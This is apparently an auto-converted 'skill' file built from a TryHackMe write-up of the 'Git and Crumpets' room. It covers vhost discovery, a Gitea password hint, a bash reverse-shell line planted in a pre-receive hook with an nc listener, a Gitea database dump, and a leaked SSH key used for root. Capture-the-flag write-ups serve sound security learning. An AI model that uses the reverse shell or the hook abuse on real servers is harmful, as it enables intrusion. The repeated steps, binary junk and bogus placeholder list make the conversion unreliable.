---
id: challenge-git-and-crumpets-8460ce
name: Git and Crumpets
description: Git and Crumpet ============ Initial nmap scan
category: misc
triggers: [git and crumpets, networking, unknown, git, crumpets]
tools: [nmap, curl, netcat, python, strings, file, hydra, git]
artifacts: [.db]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-17e8c1aa04ce
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Git and Crumpets

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-17e8c1aa04ce.json` (`TECH-9EE6F95B45898474`)
**Source validation:** `imported`

## When to use

- Git and Crumpets
- networking
- Unknown

## Steps

### 1. User Flag

When we visit website it redirect to youtube, so try to curl webpage for any hidden details. Look like another site virtually hosted, add git-and-crumpets.thm and git.git-and-crumpets.thm to /etc/hosts file and visit git.git-and-crumpets.thm. we come to this page but cannot do without accout so register account with any preffered name. when we go thought site we find old commit file with hint for password here http://git.git-and-crumpets.thm/scones/cant-touch-this/commits/branch/master can find Documented artifact: (...) Nothing to see here, move along Notice: Hey guys, I set up the dev repos at git.git-and-crumpets.thm, but I haven't gotten around to setting up the DNS yet. In the meantime, here's a fun video I found! Hydra (...)

### 2. User Flag (command 2)

When we visit website it redirect to youtube, so try to curl webpage for any hidden details. Look like another site virtually hosted, add git-and-crumpets.thm and git.git-and-crumpets.thm to /etc/hosts file and visit git.git-and-crumpets.thm. we come to this page but cannot do without accout so register account with any preffered name. when we go thought site we find old commit file with hint for password here http://git.git-and-crumpets.thm/scones/cant-touch-this/commits/branch/master can find Documented artifact: 8tEXtDescription My 'Password' should be easy enough to guess E7V:W*555} &<A3Pr;5s L)';m}E) \IQG=;'1 b9UfqEi 1

### 3. User Flag (command 3)

When we visit website it redirect to youtube, so try to curl webpage for any hidden details. Look like another site virtually hosted, add git-and-crumpets.thm and git.git-and-crumpets.thm to /etc/hosts file and visit git.git-and-crumpets.thm. we come to this page but cannot do without accout so register account with any preffered name. when we go thought site we find old commit file with hint for password here http://git.git-and-crumpets.thm/scones/cant-touch-this/commits/branch/master can find

```bash
add this line in pre-recevie "/bin/sh -i >& /dev/tcp/$IP/9999 0>&1"

start nc listner "nc -lvnp 9999"

goto Repository edit "README.md" add some random word and save
```

### 4. Root Flag

In path /var/lib/gitea/data you will find gitea.db database file for git server, if we tinker with it we might find something to get root flag. scone user have admin privilege now, lets goto git webpage and see any readable files. In explore page we find new repository. We found ssh key in here. http://git.git-and-crumpets.thm/root/backup/commit/0b23539d97978fc83b763ef8a4b3882d16e71d32 save the SSH key on your PC and login with it. Happy Hacking!!!

```bash
sqlite> .tables

access                     org_user
access_token               project
action                     project_board
attachment                 project_issue
collaboration              protected_branch
comment                    public_key
commit_status              pull_request
deleted_branch             reaction
deploy_key                 release
email_address              repo_indexer_status
email_hash                 repo_redirect
external_login_user        repo_topic
follow                     repo_transfer
gpg_key                    repo_unit
gpg_key_import             repository
hook_task                  review
issue                      session
issue_assignees            star
issue_dependency           stopwatch
issue_label                task
issue_user                 team
issue_watch                team_repo
label                      team_unit
language_stat              team_user
lfs_lock                   topic
lfs_meta_object            tracked_time
login_source               two_factor
milestone                  u2f_registration
mirror                     upload
notice                     user
notification               user_open_id
oauth2_application         user_redirect
oauth2_authorization_code  version
oauth2_grant               watch
oauth2_session             webhook

sqlite> .schema user

CREATE TABLE `user` (`id` INTEGER PRIMARY KEY AUTOINCREMENT NOT NULL, `lower_name` TEXT NOT NULL, `name` TEXT NOT NULL, `ful
l_name` TEXT NULL, `email` TEXT NOT NULL, `keep_email_private` INTEGER NULL, `email_notifications_preference` TEXT DEFAULT '
enabled' NOT NULL, `passwd` TEXT NOT NULL, `passwd_hash_algo` TEXT DEFAULT 'argon2' NOT NULL, `must_change_password` INTEGER
DEFAULT 0 NOT NULL, `login_type` INTEGER NULL, `login_source` INTEGER DEFAULT 0 NOT NULL, `login_name` TEXT NULL, `type` IN
TEGER NULL, `location` TEXT NULL, `website` TEXT NULL, `rands` TEXT NULL, `salt` TEXT NULL, `language` TEXT NULL, `descripti
on` TEXT NULL, `created_unix` INTEGER NULL, `updated_unix` INTEGER NULL, `last_login_unix` INTEGER NULL, `last_repo_visibili
ty` INTEGER NULL, `max_repo_creation` INTEGER DEFAULT -1 NOT NULL, `is_active` INTEGER NULL, `is_admin` INTEGER NULL, `is_re
stricted` INTEGER DEFAULT 0 NOT NULL, `allow_git_hook` INTEGER NULL, `allow_import_local` INTEGER NULL, `allow_create_organi
zation` INTEGER DEFAULT 1 NULL, `prohibit_login` INTEGER DEFAULT 0 NOT NULL, `avatar` TEXT NOT NULL, `avatar_email` TEXT NOT
NULL, `use_custom_avatar` INTEGER NULL, `num_followers` INTEGER NULL, `num_following` INTEGER DEFAULT 0 NOT NULL, `num_star
s` INTEGER NULL, `num_repos` INTEGER NULL, `num_teams` INTEGER NULL, `num_members` INTEGER NULL, `visibility` INTEGER DEFAUL
T 0 NOT NULL, `repo_admin_change_team_access` INTEGER DEFAULT 0 NOT NULL, `diff_view_style` TEXT DEFAULT '' NOT NULL, `theme
` TEXT DEFAULT '' NOT NULL, `keep_activity_private` INTEGER DEFAULT 0 NOT NULL);
CREATE UNIQUE INDEX `UQE_user_name` ON `user` (`name`);
CREATE UNIQUE INDEX
```

## Placeholders to review

`README`, `CREATE`, `TABLE`, `INTEGER`, `PRIMARY`, `KEY`, `AUTOINCREMENT`, `NOT`, `NULL`, `TEXT`, `DEFAULT`, `TEGER`, `DEFAUL`, `UNIQUE`, `INDEX`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
